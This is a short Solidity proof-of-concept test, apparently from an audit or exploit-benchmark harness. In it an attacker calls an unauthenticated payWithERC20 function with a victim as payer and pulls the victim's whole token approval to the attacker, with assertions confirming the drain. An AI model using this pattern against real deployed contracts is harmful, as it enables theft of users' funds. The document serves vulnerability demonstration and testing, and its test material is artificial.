// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_442_L10_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal setup: victim funds and approves the protocol to spend tokens
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);

        // Attacker drains the victim's allowance to themselves via unauthenticated payWithERC20
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 1000e18, VICTIM, ATTACKER);

        uint256 victimAfter = mockToken.balanceOf(VICTIM);
        uint256 attackerAfter = mockToken.balanceOf(ATTACKER);

        assertEq(victimBefore - victimAfter, 1000e18, "victim not drained");
        assertEq(attackerAfter - attackerBefore, 1000e18, "attacker did not gain");
    }
}
